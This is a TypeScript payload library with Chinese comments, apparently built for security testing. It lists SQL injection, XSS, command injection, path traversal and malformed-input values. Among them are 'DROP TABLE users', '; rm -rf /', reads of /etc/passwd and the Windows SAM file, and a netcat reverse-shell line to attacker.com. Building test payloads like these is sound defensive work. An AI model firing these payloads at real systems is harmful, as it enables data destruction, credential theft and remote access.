/**
 * Injection Payload 库定义
 * 包含各种注入攻击 Payload 和格式异常数据
 */

import type { InjectionPayload } from './types.js';

// SQL 注入 Payload
export const SQL_INJECTION_PAYLOADS: InjectionPayload[] = [
  {
    type: 'sql',
    value: "' OR '1'='1",
    description: '经典认证绕过：条件永真的布尔逻辑'
  },
  {
    type: 'sql',
    value: "' OR 1=1 --",
    description: '使用注释符号 -- 消除后续 SQL 语句'
  },
  {
    type: 'sql',
    value: "admin' --",
    description: '用户枚举：使用注释跳过密码检查'
  },
  {
    type: 'sql',
    value: "' UNION SELECT NULL --",
    description: '联合查询：基础 UNION SELECT 注入'
  },
  {
    type: 'sql',
    value: "' UNION SELECT NULL, username, password FROM users --",
    description: '联合查询：提取特定列（username, password）'
  },
  {
    type: 'sql',
    value: "'; DROP TABLE users; --",
    description: '破坏性注入：删除表操作'
  },
  {
    type: 'sql',
    value: "1' AND SLEEP(5) --",
    description: '时间盲注：通过延迟判断条件真假'
  },
  {
    type: 'sql',
    value: "' AND 1=1 --",
    description: '布尔盲注：通过条件判断数据'
  }
];

// XSS Payload
export const XSS_PAYLOADS: InjectionPayload[] = [
  {
    type: 'xss',
    value: '<script>alert(1)</script>',
    description: '基础脚本注入：直接执行 JavaScript'
  },
  {
    type: 'xss',
    value: '<img src=x onerror="alert(\'XSS\')">',
    description: '图片事件处理：通过 onerror 属性执行代码'
  },
  {
    type: 'xss',
    value: '<svg onload="alert(\'XSS\')">',
    description: 'SVG 加载事件：SVG 元素的 onload 处理'
  },
  {
    type: 'xss',
    value: '<body onload="alert(\'XSS\')">',
    description: 'Body 加载事件：页面加载时执行'
  },
  {
    type: 'xss',
    value: '"><script>alert(String.fromCharCode(88,83,83))</script>',
    description: '编码逃逸：使用 String.fromCharCode 绕过 XSS 过滤'
  },
  {
    type: 'xss',
    value: 'javascript:alert(\'XSS\')',
    description: '协议处理：javascript 协议执行代码'
  },
  {
    type: 'xss',
    value: '<iframe src="javascript:alert(\'XSS\')">',
    description: 'iframe 注入：通过 iframe 加载 javascript 协议'
  }
];

// 命令注入 Payload
export const COMMAND_INJECTION_PAYLOADS: InjectionPayload[] = [
  {
    type: 'commandInjection',
    value: '; rm -rf /',
    description: '危险命令：递归删除文件系统（演示用）'
  },
  {
    type: 'commandInjection',
    value: '; ls -la',
    description: '列表命令：显示目录详细列表'
  },
  {
    type: 'commandInjection',
    value: '| cat /etc/passwd',
    description: '管道命令：读取系统用户文件'
  },
  {
    type: 'commandInjection',
    value: '`whoami`',
    description: '命令替换（反引号）：执行 whoami 获取当前用户'
  },
  {
    type: 'commandInjection',
    value: '$(whoami)',
    description: '命令替换（$()）：现代 shell 命令替换语法'
  },
  {
    type: 'commandInjection',
    value: '& ping 127.0.0.1',
    description: '后台命令：使用 & 在后台执行 ping'
  },
  {
    type: 'commandInjection',
    value: '| nc attacker.com 4444',
    description: '反向 shell：通过 netcat 建立反向连接'
  }
];

// 路径遍历 Payload
export const PATH_TRAVERSAL_PAYLOADS: InjectionPayload[] = [
  {
    type: 'pathTraversal',
    value: '../../etc/passwd',
    description: 'Unix 路径遍历：跳转到系统用户文件'
  },
  {
    type: 'pathTraversal',
    value: '..\\..\\windows\\system32\\config\\sam',
    description: 'Windows 路径遍历：访问 SAM 哈希数据库'
  },
  {
    type: 'pathTraversal',
    value: '/../../../../../../etc/passwd',
    description: '绝对路径逃逸：多层遍历到根目录'
  },
  {
    type: 'pathTraversal',
    value: 'file:///etc/passwd',
    description: 'file 协议：使用 file:// 协议访问本地文件'
  },
  {
    type: 'pathTraversal',
    value: '\\\\attacker.com\\share',
    description: 'UNC 路径：访问网络共享资源'
  }
];

// 格式异常数据
export interface FormatAnomaly {
  value: unknown;
  description: string;
  anomalyType: 'typeMismatch' | 'encodingIssue' | 'illegalFormat';
}

export const FORMAT_ANOMALIES: FormatAnomaly[] = [
  // 类型不匹配
  {
    value: 123,
    description: '数字代替字符串',
    anomalyType: 'typeMismatch'
  },
  {
    value: true,
    description: '布尔值代替字符串',
    anomalyType: 'typeMismatch'
  },
  {
    value: false,
    description: '假值代替字符串',
    anomalyType: 'typeMismatch'
  },
  {
    value: { key: 'value' },
    description: '对象代替字符串',
    anomalyType: 'typeMismatch'
  },

  // 编码问题
  {
    value: '\uFEFFtest',
    description: 'UTF-8 BOM 前缀',
    anomalyType: 'encodingIssue'
  },
  {
    value: 'test\x00',
    description: '包含空字节（null 字符）',
    anomalyType: 'encodingIssue'
  },
  {
    value: 'test\uFFFD',
    description: '包含替换字符（非法 Unicode）',
    anomalyType: 'encodingIssue'
  },
  {
    value: 'test\u0000\u0001',
    description: '包含控制字符',
    anomalyType: 'encodingIssue'
  },

  // 非法但看似有效格式
  {
    value: 'test@.com',
    description: '邮箱格式不完整：缺少域名本地部分',
    anomalyType: 'illegalFormat'
  },
  {
    value: '@example.com',
    description: '邮箱格式不完整：缺少邮箱本地部分',
    anomalyType: 'illegalFormat'
  },
  {
    value: 'test@.',
    description: '邮箱格式不完整：缺少域名',
    anomalyType: 'illegalFormat'
  },
  {
    value: 'test..name',
    description: 'URL 或路径：连续点',
    anomalyType: 'illegalFormat'
  },
  {
    value: 'http://.com',
    description: 'URL 格式不完整：缺少主机名',
    anomalyType: 'illegalFormat'
  }
];
